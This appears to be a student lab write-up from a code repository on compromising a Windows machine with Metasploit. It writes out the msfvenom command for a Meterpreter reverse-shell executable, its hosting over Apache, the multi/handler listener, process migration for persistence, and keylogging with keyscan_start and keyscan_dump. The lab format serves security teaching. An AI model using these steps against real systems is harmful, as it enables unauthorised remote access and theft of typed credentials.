# Compromising-windows-using-Metasploit
Compromising windows using Metasploit
# Metasploit
Compromising windows using Metasploit

# AIM:

To Compromise windows using Metasploit .

## DESIGN STEPS:

### Step 1:

Install kali linux either in partition or virtual box or in live mode

### Step 2:

Investigate on the various categories of tools as follows:

### Step 3:

Open terminal and try execute some kali linux commands

## EXECUTION STEPS AND ITS OUTPUT:

Find the attackers ip address using ifconfig
## OUTPUT:

<img width="1080" height="634" alt="Gemini_Generated_Image_1ee5283b3b7021d9 (1)" src="https://github.com/user-attachments/assets/84968e80-5944-4b3c-9f7c-c6a063282bde" />

## STARTING METASPLOIT:
## OUTPUT

<img width="1806" height="854" alt="image" src="https://github.com/user-attachments/assets/8cdbb06e-953f-4afc-9191-63082ac7ac84" />


Create a malicious executable file fun.exe using msfvenom command
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.1.2 -f exe > fun.exe
## OUTPUT:

<img width="1387" height="294" alt="image" src="https://github.com/user-attachments/assets/e0820fd6-0ae8-48d4-90e4-37ec99e3d925" />


copy the fun.exe into the apache /var/www/html folder
## OUTPUT:

<img width="753" height="123" alt="image" src="https://github.com/user-attachments/assets/dd9058e8-9430-4fd3-aadd-2ae5fb95d727" />

Start apache server
sudo systemctl apache2 start
## OUTPUT:
<img width="1080" height="146" alt="ad249fd6-cf5d-41cf-9ace-f0b691c4e8c7" src="https://github.com/user-attachments/assets/798cc6c8-319c-4635-9c62-1af974085005" />


Check the status of apache2
## OUTPUT:

<img width="1080" height="310" alt="Gemini_Generated_Image_50216c7296342e97 (1)" src="https://github.com/user-attachments/assets/0ab114b9-d470-4d39-82a6-662ddacc716f" />



Invoke msfconsole:
## OUTPUT:


<img width="1806" height="854" alt="image" src="https://github.com/user-attachments/assets/08ff533c-a139-4614-8fe0-2aaafd958938" />


Type help or a question mark "?" to see the list of all available commands you can use inside msfconsole.
## OUTPUT:

<img width="1918" height="825" alt="image" src="https://github.com/user-attachments/assets/527aece3-3bc0-4b2e-aace-16756bfcc2df" />


Starting a command and control Server
use multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 0.0.0.0

## OUTPUT:

<img width="1311" height="171" alt="image" src="https://github.com/user-attachments/assets/2d64fcb9-3db6-4241-a260-baec4b6fb0e9" />



On the target Windows machine, open a Web browser and open this URL, replacing the IP address with the IP address of your Kali machine:
http://192.168.1.2/fun.exe  ( Replace IP address appropriately)
The file "fun.exe" downloads. 
## OUTPUT:

<img width="800" height="600" alt="image" src="https://github.com/user-attachments/assets/ca2b88ca-201b-4d9e-b21a-bb1c6fd5e730" />


Bypass any warning boxes, double-click the file, and allow it to run.
## OUTPUT:


<img width="800" height="600" alt="image" src="https://github.com/user-attachments/assets/2106d797-139d-49df-b220-19a9d2074747" />

On kali/parrot give the command exploit
## OUTPUT:

<img width="1465" height="380" alt="image" src="https://github.com/user-attachments/assets/6b3a9d51-7333-4cf2-aede-a33b8dd455fb" />


To see a list of processes, at the meterpreter > prompt, execute this command:
ps  ⇒ can see the fun.exe process running with pid 1156
## OUTPUT:

<img width="1918" height="759" alt="image" src="https://github.com/user-attachments/assets/2d7864b7-ca37-4434-9714-dd8e305eef79" />


The Metasploit shell is running inside the "fun.exe" process. If the user closes that process, or logs off, the connection will be lost.
To become more persistent, we'll migrate to a process that will last longer.
Let's migrate to the winlogon process.
At the meterpreter > prompt, execute this command:

migrate -N explorer.exe
## OUTPUT:

<img width="949" height="95" alt="image" src="https://github.com/user-attachments/assets/8d81007e-60b6-4a93-b8a1-965652ed58c6" />


at meterpreter > prompt, execute this command:
netstat
A list of network connections appears, including one to a remote port of 4444, as highlighted in the image below.
Notice the "PID/Program name" value for this connection, which is redacted 
## OUTPUT:

<img width="1459" height="542" alt="image" src="https://github.com/user-attachments/assets/f87ad25d-d549-4852-a2d8-eddc7081cf3f" />


Post Exploitation
The target is now owned. Following are meterpreter commands for key capturing in the target machine
keyscan_start	Begins capturing keys typed in the target. On the Windows target, open Notepad and type in some text, such as your name.
## OUTPUT:

<img width="700" height="57" alt="image" src="https://github.com/user-attachments/assets/8b228975-e7fd-4dbd-9eb0-470d3fa9770f" />


<img width="800" height="600" alt="image" src="https://github.com/user-attachments/assets/56419be1-2bd2-4a67-929a-d3530922ad99" />


keyscan_dump	Shows the keystrokes captured so far
## OUTPUT:

<img width="874" height="147" alt="image" src="https://github.com/user-attachments/assets/5a4848e6-60c0-432e-a835-fc1d82607e45" />

## RESULT:
The Metasploit framework is  used to compromise windows and is examined successfully.


## RESULT:
The Metasploit framework is  used to compromise windows and is examined successfully.
